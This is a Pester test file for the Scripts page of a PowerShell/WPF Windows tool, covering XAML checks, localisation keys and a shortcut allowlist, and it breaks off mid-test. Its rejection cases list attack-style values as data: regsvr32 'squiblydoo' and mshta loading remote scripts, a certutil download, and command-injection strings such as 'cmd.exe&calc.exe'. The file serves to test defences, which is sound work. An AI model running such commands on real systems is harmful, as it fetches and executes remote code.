#Requires -Version 5.1
# Pester 5 - src/ui/pages/Scripts.xaml + Scripts.ps1 (ARCHITECTURE 12.2, 15, 22.1, 22.6).
# The core is faked: the manifest, the asset paths, Start-Process and the script flow are
# Mocked. No script of the pack runs and no shortcut is opened.

BeforeAll {
    $script:RepoRoot = Split-Path -Parent (Split-Path -Parent (Split-Path -Parent $PSScriptRoot))
    # Manifest first: the shortcut allowlist (Get-AkariAtalhoTargetError) is real; the stubs then replace the rest
    . (Join-Path $script:RepoRoot 'src\core\Manifest.ps1')
    . (Join-Path $script:RepoRoot 'tests\ui\_ShellStubs.ps1')
    $null = Initialize-AkariShellTestHost
    $UI = @{}
    $null = $UI.Count
    . (Join-Path $script:RepoRoot 'src\ui\Shell.ps1')
    . (Join-Path $script:RepoRoot 'src\ui\dialogs\Dialogs.ps1')
    . (Join-Path $script:RepoRoot 'src\ui\Flows.ps1')
    . (Join-Path $script:RepoRoot 'src\ui\pages\Scripts.ps1')

    function Get-TestScript {
        param([string]$Id, [string]$Arquivo = 'scripts/x.ps1', [string]$Secao = 'manutencao', [string]$Risco = 'baixo',
            [bool]$Reiniciar = $false, [bool]$Reversivel = $false, [string]$Nome, [string]$Nota, [object[]]$Argumentos, [bool]$Visivel = $true)
        $s = [ordered]@{ id = $Id; arquivo = $Arquivo; descricao = "script.$Id.desc"; risco = $Risco; reiniciar = $Reiniciar; reversivel = $Reversivel; secao = $Secao; Visivel = $Visivel }
        if ($Nome) { $s.nome = $Nome }
        if ($Nota) { $s.nota = $Nota }
        if ($Argumentos) { $s.argumentos = $Argumentos }
        [pscustomobject]$s
    }
    function Get-TestAtalho {
        param([string]$Id, [string]$Tipo = 'uri', [string]$Alvo = 'ms-settings:gaming-gamemode', [string]$Argumentos, [bool]$Visivel = $true)
        $a = [ordered]@{ id = $Id; nome = "atalho.$Id.nome"; icone = 'E7FC'; tipo = $Tipo; alvo = $Alvo; Visivel = $Visivel }
        if ($Argumentos) { $a.argumentos = $Argumentos }
        [pscustomobject]$a
    }
    function Find-TestVisual {
        param([System.Windows.DependencyObject]$Root, [type]$Type)
        $found = New-Object System.Collections.Generic.List[object]
        $stack = New-Object System.Collections.Stack
        $stack.Push($Root)
        while ($stack.Count -gt 0) {
            $node = $stack.Pop()
            if ($node -is $Type) { $found.Add($node) }
            for ($i = 0; $i -lt [System.Windows.Media.VisualTreeHelper]::GetChildrenCount($node); $i++) { $stack.Push([System.Windows.Media.VisualTreeHelper]::GetChild($node, $i)) }
        }
        $found.ToArray()
    }
    $script:ScriptsXaml = Join-Path $script:RepoRoot 'src\ui\pages\Scripts.xaml'
    $script:ScriptsPs1 = Join-Path $script:RepoRoot 'src\ui\pages\Scripts.ps1'
}

Describe 'Scripts.xaml' {
    BeforeAll {
        $script:XamlText = [System.IO.File]::ReadAllText($script:ScriptsXaml, [System.Text.Encoding]::UTF8)
        $script:Strings = @{}
        foreach ($lang in @('pt-BR', 'en')) {
            $json = ConvertFrom-Json ([System.IO.File]::ReadAllText((Join-Path $script:RepoRoot ('i18n\{0}.json' -f $lang)), [System.Text.Encoding]::UTF8))
            $script:Strings[$lang] = @($json.PSObject.Properties | ForEach-Object { $_.Name })
        }
    }

    It 'loads with the theme and the strings as a UserControl' {
        $root = [System.Windows.Markup.XamlReader]::Parse($script:XamlText)
        $root | Should -BeOfType ([System.Windows.Controls.UserControl])
    }

    It 'every global name uses the Scripts_ prefix and templates have no names' {
        $names = Get-AkariXamlGlobalName -Xml ([xml]$script:XamlText)
        $names.Count | Should -BeGreaterThan 15
        @($names | Where-Object { $_ -notmatch '^Scripts_[A-Za-z0-9]+$' }) | Should -BeNullOrEmpty
        $all = @(([xml]$script:XamlText).SelectNodes('//*[not(ancestor::*[local-name()="ControlTemplate"])]/@*[local-name()="Name"]') | ForEach-Object { $_.Value })
        @($all | Where-Object { $_ -notmatch '^Scripts_' }) | Should -BeNullOrEmpty -Because 'DataTemplate elements have no x:Name (22.6)'
        @(([xml]$script:XamlText).SelectNodes('//*[local-name()="DataTemplate"]//@*[local-name()="Name"]')).Count | Should -Be 0
    }

    It 'has no x:Class nor event attributes' {
        $script:XamlText | Should -Not -Match 'x:Class'
        $script:XamlText | Should -Not -Match '\s(Click|Checked|Loaded|MouseDown|PreviewMouseDown)='
    }

    It 'every DynamicResource exists (brushes in the theme, texts in pt-BR and en)' {
        $app = [System.Windows.Application]::Current
        $keys = @([regex]::Matches($script:XamlText, '\{DynamicResource ([^}\s]+)\}') | ForEach-Object { $_.Groups[1].Value } | Sort-Object -Unique)
        $keys.Count | Should -BeGreaterThan 10
        foreach ($k in $keys) {
            if ($k -like 'B.*') { $app.Resources.Contains($k) -or $null -ne $app.TryFindResource($k) | Should -BeTrue -Because $k; continue }
            $script:Strings['pt-BR'] | Should -Contain $k
            $script:Strings['en'] | Should -Contain $k
        }
    }

    It 'every literal Get-AkariText key of Scripts.ps1 exists in pt-BR and en' {
        $ast = [System.Management.Automation.Language.Parser]::ParseFile($script:ScriptsPs1, [ref]$null, [ref]$null)
        $calls = $ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.GetCommandName() -eq 'Get-AkariText' }, $true)
        $keys = New-Object System.Collections.Generic.List[string]
        foreach ($c in $calls) {
            $e = $c.CommandElements
            for ($i = 1; $i -lt $e.Count - 1; $i++) {
                if ($e[$i] -is [System.Management.Automation.Language.CommandParameterAst] -and $e[$i].ParameterName -eq 'Key' -and $e[$i + 1] -is [System.Management.Automation.Language.StringConstantExpressionAst]) { $keys.Add($e[$i + 1].Value) }
            }
        }
        $keys.Count | Should -BeGreaterThan 8
        foreach ($k in ($keys | Sort-Object -Unique)) {
            foreach ($lang in @('pt-BR', 'en')) {
                ($script:Strings[$lang] -contains $k -or $script:Strings[$lang] -contains ($k + '.n')) | Should -BeTrue -Because "$k ($lang)"
            }
        }
    }

    It 'uses only ASCII in the controller' {
        $text = [System.IO.File]::ReadAllText($script:ScriptsPs1, [System.Text.Encoding]::UTF8)
        ($text.ToCharArray() | Where-Object { [int]$_ -gt 127 -and [int]$_ -ne 0xFEFF }) | Should -BeNullOrEmpty
    }

    It 'runs scripts only through the flow and calls Start-Process only in Open-AkariAtalho' {
        $ast = [System.Management.Automation.Language.Parser]::ParseFile($script:ScriptsPs1, [ref]$null, [ref]$null)
        $commands = $ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] }, $true)
        @($commands | Where-Object { $_.GetCommandName() -in @('Invoke-AkariScript', 'Invoke-AkariProcess', 'Invoke-Expression', 'Start-Job') }) | Should -BeNullOrEmpty
        $start = @($commands | Where-Object { $_.GetCommandName() -eq 'Start-Process' })
        $start.Count | Should -BeGreaterThan 0
        foreach ($c in $start) {
            $fn = $c.Parent
            while ($null -ne $fn -and $fn -isnot [System.Management.Automation.Language.FunctionDefinitionAst]) { $fn = $fn.Parent }
            $fn.Name | Should -Be 'Open-AkariAtalho'
        }
    }
}

Describe 'Scripts.ps1 rows' {
    BeforeEach {
        Reset-AkariShellTestState
        $script:AkariScripts = $null
    }

    Context 'ConvertTo-AkariScriptRow' {
        It 'maps a scripts.json item to a ScriptRow' {
            $s = Get-TestScript -Id 'reparo' -Arquivo 'scripts/manutencao.ps1' -Risco 'medio' -Reiniciar $true -Nome 'script.reparo.nome' -Nota 'script.reparo.nota' -Argumentos @('-Acao', 'Integridade')
            $r = ConvertTo-AkariScriptRow -Script $s
            $r['Id'] | Should -Be 'reparo'
            $r['Arquivo'] | Should -Be 'manutencao.ps1'
            $r['Titulo'] | Should -Be 'script.reparo.nome'
            $r['TituloArquivo'] | Should -BeFalse
            $r['Descricao'] | Should -Be 'script.reparo.desc'
            $r['Nota'] | Should -Be 'script.reparo.nota'
            $r['Risco'] | Should -Be 'medio'
            $r['RiscoRotulo'] | Should -Be 'risco.medio'
            $r['RiscoRotuloLongo'] | Should -Be 'risco.rotulo.medio'
            $r['Tipo'] | Should -Be 'ps1'
            $r['Argumentos'] | Should -Be '-Acao Integridade'
            $r['Reiniciar'] | Should -BeTrue
            $r['Secao'] | Should -Be 'manutencao'
            $r['Caminho'] | Should -Be 'C:\assets\scripts/manutencao.ps1'
            $r['Selecionado'] | Should -BeFalse
            [object]::ReferenceEquals($r['Script'], $s) | Should -BeTrue
        }

        It 'without nome the title is the file name (mono) and .cmd is a bat' {
            $r = ConvertTo-AkariScriptRow -Script (Get-TestScript -Id 'limpar' -Arquivo 'scripts/limpar-temp.cmd')
            $r['Titulo'] | Should -Be 'limpar-temp.cmd'
            $r['TituloArquivo'] | Should -BeTrue
            $r['Tipo'] | Should -Be 'bat'
            $r['Argumentos'] | Should -Be ''
        }

        It 'a path that cannot be resolved leaves Caminho empty and logs AVISO' {
            Mock Resolve-AkariAssetPath { throw 'outside assets' }
            $r = ConvertTo-AkariScriptRow -Script (Get-TestScript -Id 'x')
            $r['Caminho'] | Should -Be ''
            @($script:StubLogCalls | Where-Object { $_.Level -eq 'AVISO' }).Count | Should -Be 1
        }
    }

    Context 'Get-AkariScriptsNote' {
        It 'uses the nota key when there is one' {
            Get-AkariScriptsNote -Script (Get-TestScript -Id 'a' -Nota 'script.a.nota') | Should -Be 'script.a.nota'
        }
        It 'builds <Expected> from reiniciar and reversivel' -ForEach @(
            @{ R = $false; V = $false; Expected = 'scripts.nota.semReiniciocomum.separadorscripts.nota.naoReversivel' }
            @{ R = $true; V = $true; Expected = 'scripts.nota.exigeReiniciocomum.separadorscripts.nota.reversivel' }
        ) {
            Get-AkariScriptsNote -Script (Get-TestScript -Id 'a' -Reiniciar $R -Reversivel $V) | Should -Be $Expected
        }
    }

    Context 'ConvertTo-AkariAtalhoRow' {
        It 'turns the hex icon into the glyph character' {
            $a = Get-TestAtalho -Id 'modo-de-jogo'
            $r = ConvertTo-AkariAtalhoRow -Atalho $a
            $r['Id'] | Should -Be 'modo-de-jogo'
            $r['Nome'] | Should -Be 'atalho.modo-de-jogo.nome'
            $r['Icone'] | Should -Be ([string][char]0xE7FC)
            [object]::ReferenceEquals($r['Atalho'], $a) | Should -BeTrue
        }
    }

    Context 'viewer lines' {
        It 'classifies <Text> (<Tipo>) as <Expected>' -ForEach @(
            @{ Text = '@echo off'; Tipo = 'bat'; Expected = 'eco' }
            @{ Text = ':: comentario'; Tipo = 'bat'; Expected = 'comentario' }
            @{ Text = 'REM antigo'; Tipo = 'bat'; Expected = 'comentario' }
            @{ Text = 'del /f /q "%TEMP%\*"'; Tipo = 'bat'; Expected = 'comando' }
            @{ Text = 'exit /b 0'; Tipo = 'bat'; Expected = 'comando' }
            @{ Text = '  "texto solto"'; Tipo = 'bat'; Expected = 'texto' }
            @{ Text = '# Akari'; Tipo = 'ps1'; Expected = 'comentario' }
            @{ Text = 'Write-Output "x"'; Tipo = 'ps1'; Expected = 'eco' }
            @{ Text = '$apps = @('; Tipo = 'ps1'; Expected = 'comando' }
            @{ Text = '  Get-AppxPackage -Name $a'; Tipo = 'ps1'; Expected = 'comando' }
            @{ Text = 'foreach ($a in $apps) {'; Tipo = 'ps1'; Expected = 'comando' }
            @{ Text = '  "Clipchamp.Clipchamp",'; Tipo = 'ps1'; Expected = 'texto' }
            @{ Text = '}'; Tipo = 'ps1'; Expected = 'texto' }
            @{ Text = ''; Tipo = 'ps1'; Expected = 'texto' }
        ) {
            Get-AkariScriptsLineClass -Text $Text -Tipo $Tipo | Should -Be $Expected
        }

        It 'numbers the lines, keeps empty lines visible and treats a ps1 block comment as comment' {
            $rows = ConvertTo-AkariScriptsCodeLine -Line @('<#', '.SYNOPSIS', '#>', '', "`tparam()") -Tipo 'ps1'
            $rows.Count | Should -Be 5
            @($rows | ForEach-Object { $_['Classe'] }) | Should -Be @('comentario', 'comentario', 'comentario', 'texto', 'comando')
            $rows[0]['Numero'] | Should -Be '1'
            $rows[3]['Texto'] | Should -Be ' '
            $rows[4]['Texto'] | Should -Be '    param()'
        }

        It 'returns an empty array for a file without lines' {
            $rows = ConvertTo-AkariScriptsCodeLine -Line @() -Tipo 'bat'
            , $rows | Should -BeOfType ([object[]])
            $rows.Count | Should -Be 0
        }

        It 'formats the viewer header with the line count and the arguments' {
            Format-AkariScriptsViewerInfo -Linhas 19 | Should -Be 'scripts.visualizador.linhas.n|19'
            Format-AkariScriptsViewerInfo -Linhas 1 -Argumentos '-Acao X' | Should -Be 'scripts.visualizador.linhas.um|1comum.separadorscripts.visualizador.argumentos|-Acao X'
        }
    }
}

Describe 'Windows shortcuts' {
    BeforeEach {
        Reset-AkariShellTestState
        $script:AkariScripts = $null
    }

    Context 'Resolve-AkariAtalhoCommand' {
        It 'keeps a settings uri as it is' {
            $c = Resolve-AkariAtalhoCommand -Atalho (Get-TestAtalho -Id 'a' -Alvo 'ms-settings:gaming-gamemode')
            $c.FilePath | Should -Be 'ms-settings:gaming-gamemode'
            $c.Arguments | Should -Be ''
            (Resolve-AkariAtalhoCommand -Atalho (Get-TestAtalho -Id 'a' -Alvo 'windowsdefender:')).FilePath | Should -Be 'windowsdefender:'
        }

        It 'resolves a command to its absolute path in System32' {
            Mock Test-Path { $true }
            $c = Resolve-AkariAtalhoCommand -Atalho (Get-TestAtalho -Id 'p' -Tipo 'comando' -Alvo 'control.exe' -Argumentos 'powercfg.cpl')
            $c.FilePath | Should -Be (Join-Path (Join-Path $env:SystemRoot 'System32') 'control.exe')
            $c.Arguments | Should -Be 'powercfg.cpl'
            Should -Invoke Test-Path -Times 1 -Exactly -ParameterFilter { $LiteralPath -eq (Join-Path (Join-Path $env:SystemRoot 'System32') 'control.exe') -and $PathType -eq 'Leaf' }
            Should -Invoke Test-Path -Times 1 -Exactly -ParameterFilter { $LiteralPath -eq (Join-Path (Join-Path $env:SystemRoot 'System32') 'powercfg.cpl') -and $PathType -eq 'Leaf' }
        }

        It 'accepts the allowlisted programs with their own argument rule' {
            Mock Test-Path { $true }
            (Resolve-AkariAtalhoCommand -Atalho (Get-TestAtalho -Id 'r' -Tipo 'comando' -Alvo 'perfmon.exe' -Argumentos '/res')).Arguments | Should -Be '/res'
            (Resolve-AkariAtalhoCommand -Atalho (Get-TestAtalho -Id 't' -Tipo 'comando' -Alvo 'Taskmgr.exe')).Arguments | Should -Be ''
            (Resolve-AkariAtalhoCommand -Atalho (Get-TestAtalho -Id 'd' -Tipo 'comando' -Alvo 'devmgmt.msc')).FilePath | Should -Be (Join-Path (Join-Path $env:SystemRoot 'System32') 'devmgmt.msc')
        }

        It 'refuses <Why>' -ForEach @(
            @{ Why = 'a web uri'; Tipo = 'uri'; Alvo = 'https://example.com'; Argumentos = $null }
            @{ Why = 'a uri with arguments'; Tipo = 'uri'; Alvo = 'ms-settings:display'; Argumentos = 'x' }
            @{ Why = 'a uri in upper case'; Tipo = 'uri'; Alvo = 'MS-SETTINGS:display'; Argumentos = $null }
            @{ Why = 'a uri with a trailing newline'; Tipo = 'uri'; Alvo = "ms-settings:display`n"; Argumentos = $null }
            @{ Why = 'a relative path'; Tipo = 'comando'; Alvo = '..\x.exe'; Argumentos = $null }
            @{ Why = 'an absolute path'; Tipo = 'comando'; Alvo = 'C:\Temp\x.exe'; Argumentos = $null }
            @{ Why = 'a script file'; Tipo = 'comando'; Alvo = 'x.ps1'; Argumentos = $null }
            @{ Why = 'shell metacharacters in the command'; Tipo = 'comando'; Alvo = 'cmd.exe&calc.exe'; Argumentos = $null }
            @{ Why = 'shell metacharacters in the arguments'; Tipo = 'comando'; Alvo = 'control.exe'; Argumentos = 'a & calc' }
            @{ Why = 'parent folders in the arguments'; Tipo = 'comando'; Alvo = 'control.exe'; Argumentos = '../x.cpl' }
            @{ Why = 'control.exe with extra arguments'; Tipo = 'comando'; Alvo = 'control.exe'; Argumentos = 'powercfg.cpl /x' }
            @{ Why = 'control.exe with a trailing newline'; Tipo = 'comando'; Alvo = 'control.exe'; Argumentos = "powercfg.cpl`n" }
            @{ Why = 'perfmon.exe with other arguments'; Tipo = 'comando'; Alvo = 'perfmon.exe'; Argumentos = '/report' }
            @{ Why = 'a no-argument program with arguments'; Tipo = 'comando'; Alvo = 'rstrui.exe'; Argumentos = '/offline' }
            @{ Why = 'a .msc with arguments'; Tipo = 'comando'; Alvo = 'services.msc'; Argumentos = '/s' }
            @{ Why = 'a command with a trailing newline'; Tipo = 'comando'; Alvo = "rstrui.exe`n"; Argumentos = $null }
            @{ Why = 'regsvr32 (squiblydoo)'; Tipo = 'comando'; Alvo = 'regsvr32.exe'; Argumentos = '/s /n /u /i:http://x/y.sct scrobj.dll' }
            @{ Why = 'mshta'; Tipo = 'comando'; Alvo = 'mshta.exe'; Argumentos = 'http://x/y.hta' }
            @{ Why = 'cmd.exe'; Tipo = 'comando'; Alvo = 'cmd.exe'; Argumentos = '/c start calc' }
            @{ Why = 'certutil'; Tipo = 'comando'; Alvo = 'certutil.exe'; Argumentos = '-urlcache -split -f http://x/y' }
            @{ Why = 'powershell.exe'; Tipo = 'comando'; Alvo = 'powershell.exe'; Argumentos = $null }
            @{ Why = 'rundll32.exe'; Tipo = 'comando'; Alvo = 'rundll32.exe'; Argumentos = 'shell32.dll,Control_RunDLL' }
            @{ Why = 'wscript.exe'; Tipo = 'comando'; Alvo = 'wscript.exe'; Argumentos = $null }
            @{ Why = 'cscript.exe'; Tipo = 'comando'; Alvo = 'cscript.exe'; Argumentos = $null }
            @{ Why = 'an unknown type'; Tipo = 'url'; Alvo = 'x.exe'; Argumentos = $null }
        ) {
            Mock Test-Path { $true }
            $a = Get-TestAtalho -Id 'x' -Tipo $Tipo -Alvo $Alvo -Argumentos $Argumentos
            { Resolve-AkariAtalhoCommand -Atalho $a } | Should -Throw
        }

        It 'refuses a command or a control panel file that does not exist in System32' {
            Mock Test-Path { $false }
            { Resolve-AkariAtalhoCommand -Atalho (Get-TestAtalho -Id 'x' -Tipo 'comando' -Alvo 'naoexiste.msc') } | Should -Throw
            Mock Test-Path { $LiteralPath -like '*control.exe' }
            { Resolve-AkariAtalhoCommand -Atalho (Get-TestAtalho -Id 'x' -Tipo 'comando' -Alvo 'control.exe' -Argumentos 'naoexiste.cpl') } | Should -Throw
        }
    }

    Context 'Open-AkariAtalho' {
        BeforeEach {
            Mock Start-Process {}
            Mock Show-AkariToast {}
            Mock Test-Path { $true }
        }

        It 'opens a command by absolute path with its arguments and logs INFO' {
            $row = ConvertTo-AkariAtalhoRow -Atalho (Get-TestAtalho -Id 'recursos' -Tipo 'comando' -Alvo 'perfmon.exe' -Argumentos '/res')
            Open-AkariAtalho -Row $row
            Should -Invoke Start-Process -Times 1 -Exactly -ParameterFilter { $FilePath -eq (Join-Path (Join-Path $env:SystemRoot 'System32') 'perfmon.exe') -and $ArgumentList -eq '/res' }
            @($script:StubLogCalls | Where-Object { $_.Level -eq 'INFO' -and $_.Message -eq 'log.msg.atalho|atalho.recursos.nome' }).Count | Should -Be 1
            Should -Invoke Show-AkariToast -Times 0 -Exactly
        }

        It 'opens a settings uri without arguments' {
            Open-AkariAtalho -Row (ConvertTo-AkariAtalhoRow -Atalho (Get-TestAtalho -Id 'jogo'))
            Should -Invoke Start-Process -Times 1 -Exactly -ParameterFilter { $FilePath -eq 'ms-settings:gaming-gamemode' -and $null -eq $ArgumentList }
        }

        It 'an invalid shortcut never reaches Start-Process: toast + AVISO' {
            Open-AkariAtalho -Row (ConvertTo-AkariAtalhoRow -Atalho (Get-TestAtalho -Id 'mau' -Tipo 'comando' -Alvo 'cmd.exe /c calc'))
            Should -Invoke Start-Process -Times 0 -Exactly
            Should -Invoke Show-AkariToast -Times 1 -Exactly -ParameterFilter { $Text -eq 'scripts.atalhos.erro|atalho.mau.nome' }
            @($script:StubLogCalls | Where-Object { $_.Level -eq 'AVISO' }).Count | Should -Be 1
        }

        It 'a Start-Process failure shows the toast' {
            Mock Start-Process { throw 'not found' }
            Open-AkariAtalho -Row (ConvertTo-AkariAtalhoRow -Atalho (Get-TestAtalho -Id 'jogo'))
            Should -Invoke Show-AkariToast -Times 1 -Exactly -ParameterFilter { $Text -eq 'scripts.atalhos.erro|atalho.jogo.nome' }
        }
    }
}

Describe 'Scripts.ps1 page' {
    BeforeEach {
        Reset-AkariShellTestState
        $script:AkariScripts = $null
        $null = Initialize-AkariMainWindow
        $folder = Join-Path $TestDrive 'scripts'
        $null = New-Item -ItemType Directory -Path $folder -Force
        [System.IO.File]::WriteAllLines((Join-Path $folder 'detector.ps1'), [string[]]@('# detector', 'Write-Output "x"', '$a = 1'))
        [System.IO.File]::WriteAllLines((Join-Path $folder 'manutencao.ps1'), [string[]]@('param([string]$Acao)', 'exit 0'))
        Mock Resolve-AkariAssetPath { Join-Path $TestDrive ($RelativePath.Replace('/', '\')) }
        Mock Get-AkariPath { [string]$TestDrive } -ParameterFilter { $Name -eq 'Assets' }
        Mock Get-AkariManifest {
            [pscustomobject]@{
                Scripts = @(
                    (Get-TestScript -Id 'detector' -Arquivo 'scripts/detector.ps1' -Secao 'scripts' -Nome 'script.detector.nome'),
                    (Get-TestScript -Id 'reparo' -Arquivo 'scripts/manutencao.ps1' -Nome 'script.reparo.nome' -Argumentos @('-Acao', 'Integridade') -Reiniciar $true),
                    (Get-TestScript -Id 'shader' -Arquivo 'scripts/manutencao.ps1' -Nome 'script.shader.nome' -Argumentos @('-Acao', 'ShaderCache')),
                    (Get-TestScript -Id 'oculto' -Arquivo 'scripts/manutencao.ps1' -Visivel $false)
                )
                Atalhos = @((Get-TestAtalho -Id 'jogo'), (Get-TestAtalho -Id 'gpedit' -Tipo 'comando' -Alvo 'gpedit.msc' -Visivel $false), (Get-TestAtalho -Id 'som' -Tipo 'comando' -Alvo 'control.exe' -Argumentos 'mmsys.cpl'))
            }
        }
        $script:Root = Initialize-AkariScriptsPage
    }

    It 'Initialize returns the root, counts the visible items per chip and opens Scripts with the first item' {
        $script:Root | Should -BeOfType ([System.Windows.Controls.UserControl])
        $UI.Scripts_ChipScripts.Tag | Should -Be '1'
        $UI.Scripts_ChipManutencao.Tag | Should -Be '2'
        $UI.Scripts_ChipAtalhos.Tag | Should -Be '2'
        $UI.Scripts_ChipScripts.IsChecked | Should -BeTrue
        $state = Get-AkariScriptsState
        $state.Lista.Count | Should -Be 1
        $state.Atual['Id'] | Should -Be 'detector'
        $state.Atual['Selecionado'] | Should -BeTrue
        $state.Atual['Info'] | Should -Be 'scripts.visualizador.linhas.n|3'
        $UI.Scripts_RodapeScript.DataContext | Should -Be $state.Atual
        $UI.Scripts_VisCabecalho.DataContext | Should -Be $state.Atual
        $UI.Scripts_Executar.IsEnabled | Should -BeTrue
        $UI.Scripts_AbrirPasta.IsEnabled | Should -BeTrue
    }

    It 'the viewer shows the numbered and classified lines of the selected file' {
        $code = @($UI.Scripts_Codigo.ItemsSource)
        $code.Count | Should -Be 3
        @($code | ForEach-Object { $_['Classe'] }) | Should -Be @('comentario', 'eco', 'comando')
        $code[2]['Numero'] | Should -Be '3'
    }

    It 'reads only files inside assets\scripts (<Rel> -> <Expected>)' -ForEach @(
        @{ Rel = 'scripts\detector.ps1'; Expected = $true }
        @{ Rel = 'scripts\sub\x.ps1'; Expected = $true }
        @{ Rel = 'tweaks\a.ps1'; Expected = $false }
        @{ Rel = 'scripts\..\fora.ps1'; Expected = $false }
        @{ Rel = 'scriptsX\a.ps1'; Expected = $false }
        @{ Rel = 'scripts\'; Expected = $false }
    ) {
        Test-AkariScriptsPath -Path (Join-Path $TestDrive $Rel) | Should -Be $Expected
    }

    It 'a file outside assets\scripts is never read: no lines and AVISO' {
        $outside = Join-Path $TestDrive 'fora.ps1'
        [System.IO.File]::WriteAllLines($outside, [string[]]@('segredo'))
        $script:StubLogCalls.Clear()
        $lines = Read-AkariScriptsFile -Path $outside
        $lines.Count | Should -Be 0
        @($script:StubLogCalls | Where-Object { $_.Level -eq 'AVISO' }).Count | Should -Be 1
        $row = ConvertTo-AkariScriptRow -Script (Get-TestScript -Id 'fora' -Arquivo 'scripts/x.ps1')
        $row['Caminho'] = Join-Path $TestDrive 'scripts\..\fora.ps1'
        (Get-AkariScriptsState).Lista.Add($row)
        Select-AkariScriptsRow -Row $row
        @($UI.Scripts_Codigo.ItemsSource).Count | Should -Be 0
        $UI.Scripts_Copiar.IsEnabled | Should -BeFalse
    }

    It 'the Manutencao chip lists only its visible scripts and remembers the selection per section' {
        $UI.Scripts_ChipManutencao.IsChecked = $true
        $state = Get-AkariScriptsState
        $state.Secao | Should -Be 'manutencao'
        @($state.Lista | ForEach-Object { $_['Id'] }) | Should -Be @('reparo', 'shader')
        $state.Atual['Id'] | Should -Be 'reparo'
        $state.Atual['Info'] | Should -Be 'scripts.visualizador.linhas.n|2comum.separadorscripts.visualizador.argumentos|-Acao Integridade'
        Select-AkariScriptsRow -Row $state.Lista[1]
        $state.Lista[0]['Selecionado'] | Should -BeFalse
        $state.Lista[1]['Selecionado'] | Should -BeTrue
        $UI.Scripts_ChipScripts.IsChecked = $true
        $state.Atual['Id'] | Should -Be 'detector'
        $UI.Scripts_ChipManutencao.IsChecked = $true
        $state.Atual['Id'] | Should -Be 'shader'
    }

    It 'the Atalhos chip shows the full-width grid with the visible shortcuts and hides the script footer' {
        $UI.Scripts_ChipAtalhos.IsChecked = $true
        $UI.Scripts_AtalhosHost.Visibility | Should -Be 'Visible'
        $UI.Scripts_ListaHost.Visibility | Should -Be 'Collapsed'
        $UI.Scripts_Visualizador.Visibility | Should -Be 'Collapsed'
        $UI.Scripts_RodapeScript.Visibility | Should -Be 'Collapsed'
        $UI.Scripts_Acoes.Visibility | Should -Be 'Collapsed'
        $UI.Scripts_RodapeAtalhos.Visibility | Should -Be 'Visible'
        $UI.Scripts_Vazio.Visibility | Should -Be 'Collapsed'
        @($UI.Scripts_Atalhos.ItemsSource | ForEach-Object { $_['Id'] }) | Should -Be @('jogo', 'som')
        $UI.Scripts_ChipScripts.IsChecked = $true
        $UI.Scripts_AtalhosHost.Visibility | Should -Be 'Collapsed'
        $UI.Scripts_ListaHost.Visibility | Should -Be 'Visible'
        $UI.Scripts_RodapeScript.Visibility | Should -Be 'Visible'
    }

    It 'a section without visible items shows the empty state' {
        Mock Get-AkariManifest { [pscustomobject]@{ Scripts = @((Get-TestScript -Id 'reparo' -Arquivo 'scripts/manutencao.ps1')); Atalhos = @() } }
        Sync-AkariScriptsPage
        $UI.Scripts_Vazio.Visibility | Should -Be 'Visible'
        $UI.Scripts_Vazio.Text | Should -Be (Get-AkariShellTestString -Key 'scripts.vazio')
        $UI.Scripts_ListaHost.Visibility | Should -Be 'Collapsed'
        $UI.Scripts_Acoes.Visibility | Should -Be 'Collapsed'
        (Get-AkariScriptsState).Atual | Should -BeNullOrEmpty
        Show-AkariScriptsSection -Secao 'atalhos'
        $UI.Scripts_Vazio.Text | Should -Be (Get-AkariShellTestString -Key 'scripts.atalhos.vazio')
        $UI.Scripts_AtalhosHost.Visibility | Should -Be 'Collapsed'
    }

    It 'a manifest that cannot be read leaves the page empty with AVISO' {
        Mock Get-AkariManifest { throw 'not imported' }
        Sync-AkariScriptsPage
        (Get-AkariScriptsState).Rows.Count | Should -Be 0
        $UI.Scripts_Vazio.Visibility | Should -Be 'Visible'
        @($script:StubLogCalls | Where-Object { $_.Level -eq 'AVISO' }).Count | Should -BeGreaterThan 0
    }

    It 'Sync keeps the selected script of the current section' {
        $UI.Scripts_ChipManutencao.IsChecked = $true
        Select-AkariScriptsRow -Row (Get-AkariScriptsState).Lista[1]
        Sync-AkariScriptsPage
        (Get-AkariScriptsState).Atual['Id'] | Should -Be 'shader'
        (Get-AkariScriptsState).Secao | Should -Be 'manutencao'
    }

    It 'Enter -Parameter @{ Secao } opens that section' {
        Enter-AkariScriptsPage -Parameter @{ Secao = 'atalhos' }
        $UI.Scripts_ChipAtalhos.IsChecked | Should -BeTrue
        Enter-AkariScriptsPage -Parameter @{ Secao = 'invalida' }
        (Get-AkariScriptsState).Secao | Should -Be 'atalhos'
        Exit-AkariScriptsPage
    }

    Context 'actions' {
        BeforeEach {
            Mock Invoke-AkariScriptFlow {}
            Mock Open-AkariPath {}
            Mock Start-Process {}
        }

        It 'Executar hands the selected manifest item to Invoke-AkariScriptFlow (nothing runs here)' {
            $UI.Scripts_ChipManutencao.IsChecked = $true
            $UI.Scripts_Executar.RaiseEvent([System.Windows.RoutedEventArgs]::new([System.Windows.Controls.Button]::ClickEvent))
            Should -Invoke Invoke-AkariScriptFlow -Times 1 -Exactly -ParameterFilter { $Script.id -eq 'reparo' -and $Script.arquivo -eq 'scripts/manutencao.ps1' }
            Should -Invoke Start-Process -Times 0 -Exactly
        }

        It 'Abrir pasta selects the file in Explorer' {
            $UI.Scripts_AbrirPasta.RaiseEvent([System.Windows.RoutedEventArgs]::new([System.Windows.Controls.Button]::ClickEvent))
            Should -Invoke Open-AkariPath -Times 1 -Exactly -ParameterFilter { $Path -eq (Join-Path $TestDrive 'scripts\detector.ps1') -and $Select }
        }

        It 'the card buttons reach the list handler through Uid selecionar' {
            $UI.Scripts_ChipManutencao.IsChecked = $true
            $script:Root.Measure([System.Windows.Size]::new(880, 640))
            $script:Root.Arrange([System.Windows.Rect]::new(0, 0, 880, 640))
            $script:Root.UpdateLayout()
            $cards = @(Find-TestVisual -Root $UI.Scripts_Lista -Type ([System.Windows.Controls.Button]) | Where-Object { $_.Uid -eq 'selecionar' })
            $cards.Count | Should -Be 2
            $shader = $cards | Where-Object { $_.DataContext['Id'] -eq 'shader' }
            $shader.RaiseEvent([System.Windows.RoutedEventArgs]::new([System.Windows.Controls.Button]::ClickEvent))
            (Get-AkariScriptsState).Atual['Id'] | Should -Be 'shader'
            Should -Invoke Invoke-AkariScriptFlow -Times 0 -Exactly
        }

        It 'the shortcut buttons reach the handler through Uid abrir and open the validated target' {
